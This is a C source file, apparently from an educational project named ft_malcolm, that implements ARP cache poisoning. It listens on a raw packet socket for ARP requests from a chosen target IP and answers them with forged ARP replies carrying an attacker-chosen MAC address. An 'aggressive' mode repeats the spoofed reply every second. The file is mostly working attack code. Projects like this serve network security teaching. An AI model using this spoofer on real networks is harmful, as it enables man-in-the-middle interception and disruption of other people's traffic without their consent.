#include "../includes/main.h"

int create_socket(interface_info_t *interface) {
    int raw_socket;
    int socket_bind;
    struct sockaddr_ll server_addr;

    raw_socket = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (raw_socket < 0) {
        fprintf(stderr, "ft_malcolm: socket() failed\n");
        return -1;
    }

    ft_bzero(&server_addr, sizeof(struct sockaddr_ll));
    server_addr.sll_family = AF_PACKET;
    server_addr.sll_protocol = htons(ETH_P_ARP);
    server_addr.sll_ifindex = interface->index;

    socket_bind = bind(raw_socket, (struct sockaddr*)&server_addr, sizeof(server_addr));
    if (socket_bind < 0) {
        fprintf(stderr, "ft_malcolm: bind() failed\n");
        close(raw_socket);
        return -1;
    }

    return raw_socket;
}

int set_timeout(cli_arg_t *cli_args, int socket_fd) {
    if (cli_args->flags->force) {
        struct timeval time;
        ft_bzero(&time, sizeof(time));
        time.tv_sec = 1;
        if (setsockopt(socket_fd, SOL_SOCKET, SO_RCVTIMEO, &time, sizeof(time)) != 0) {
            fprintf(stderr, "ft_malcolm: setsockopt() failed\n");
            return 1;
        }
    }
    return 0;
}

int send_reply(server_info_t *server, unsigned char *buffer) {
    struct sockaddr_ll addr;
    ft_bzero(&addr, sizeof(addr));
    addr.sll_halen = 6;
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = server->interface->index;
    ft_memcpy(addr.sll_addr, server->cli_args->target_MAC, sizeof(server->cli_args->target_MAC));

    server->arp->oper = htons(2);
    server->arp->htype = htons(1);
    server->arp->ptype = htons(0x800);
    server->arp->halen = 6;
    server->arp->plen  = 4;
    ft_memcpy(server->arp->sha, server->cli_args->source_MAC, sizeof(server->cli_args->source_MAC));
    ft_memcpy(server->arp->tha, server->cli_args->target_MAC, sizeof(server->cli_args->target_MAC));
    ft_memcpy(server->arp->spa, &server->cli_args->source_IP.s_addr, sizeof(server->cli_args->source_IP.s_addr));
    ft_memcpy(server->arp->tpa, &server->cli_args->target_IP.s_addr, sizeof(server->cli_args->target_IP.s_addr));

    ft_memcpy(server->eth_head->destination_MAC, server->cli_args->target_MAC, sizeof(server->cli_args->target_MAC));
    ft_memcpy(server->eth_head->source_MAC, server->interface->MAC, sizeof(server->interface->MAC));
    server->eth_head->type = htons(ETH_P_ARP);


    if (server->cli_args->flags->force == 0)
        printf("Sending an ARP reply...\n");
    if (server->cli_args->flags->verbose) {
        print_packet_verbose(server->eth_head, server->arp);
    }
    ssize_t send = sendto(server->socket_fd, buffer, sizeof(eth_head_t) + sizeof(arp_packet_t), 0, (struct sockaddr *)&addr, sizeof(addr));
    if (send <= 0) {
        fprintf(stderr, "ft_malcolm: sendto() failed\n");
        return 1;
    }
    return 0;
}

int aggressive(server_info_t *server, unsigned char *buffer, size_t len) {
    struct timeval t1, t2;
    ft_bzero(&t1, sizeof(struct timeval));
    ft_bzero(&t2, sizeof(struct timeval));
    while (1) {
        ssize_t rec = recvfrom(server->socket_fd, buffer, len, 0, NULL, NULL);
        if (g_shutdown == 1) {
            close(server->socket_fd);
            return 0;
        }
        if (rec == -1 && errno != EAGAIN) {
            fprintf(stderr, "ft_malcolm: recvfrom() failed\n");
            return 1;
        }
        if (rec > 0) {
            if (ntohs(server->arp->oper) == 1) {
                if (!ft_memcmp(&server->arp->spa, &server->cli_args->target_IP.s_addr,\
                     sizeof(server->cli_args->target_IP.s_addr)) &&
                    !ft_memcmp(&server->arp->tpa, &server->cli_args->source_IP.s_addr,\
                     sizeof(server->cli_args->source_IP.s_addr))) {
                    print_request(server->eth_head, server->arp, server->cli_args);
                }
            }
            else
                continue;
        }
        gettimeofday(&t1, NULL);
        if (t1.tv_sec - t2.tv_sec >= 1) {
            if (send_reply(server, buffer))
                return 1;
            gettimeofday(&t2, NULL);
        }
    }
    return 0;
}

int start(server_info_t *server) {
    unsigned char buffer[100];
    eth_head_t *eth_head = (eth_head_t *)buffer;
    arp_packet_t *arp = (arp_packet_t *)(buffer + sizeof(eth_head_t));
    server->arp = arp;
    server->eth_head = eth_head;

    if (set_timeout(server->cli_args, server->socket_fd))
        return -1;

    if (server->cli_args->flags->force) {
        if (aggressive(server, buffer, sizeof(buffer)) == 0)
            return 0;
        else
            return -1;
    }
    else {
        while (1) {
            ssize_t rec = recvfrom(server->socket_fd, buffer, sizeof(buffer), 0, NULL, NULL);
            if (g_shutdown == 1) {
                close(server->socket_fd);
                return 0;
            }
            if (rec > 0) {
                if (ntohs(arp->oper) == 1) {
                    if (!ft_memcmp(&arp->spa, &server->cli_args->target_IP.s_addr,\
                         sizeof(server->cli_args->target_IP.s_addr)) &&
                        !ft_memcmp(&arp->tpa, &server->cli_args->source_IP.s_addr,\
                         sizeof(server->cli_args->source_IP.s_addr))) {
                        print_request(eth_head, arp, server->cli_args);
                        if (!server->cli_args->flags->force)
                            break;
                    }
                }
                else
                    continue;
            }
            else if (rec == -1) {
                fprintf(stderr, "ft_malcolm: recvfrom() failed\n");
                return -1;
            }
        }
        if (send_reply(server, buffer))
            return -1;
    }


    close(server->socket_fd);
    return 0;
}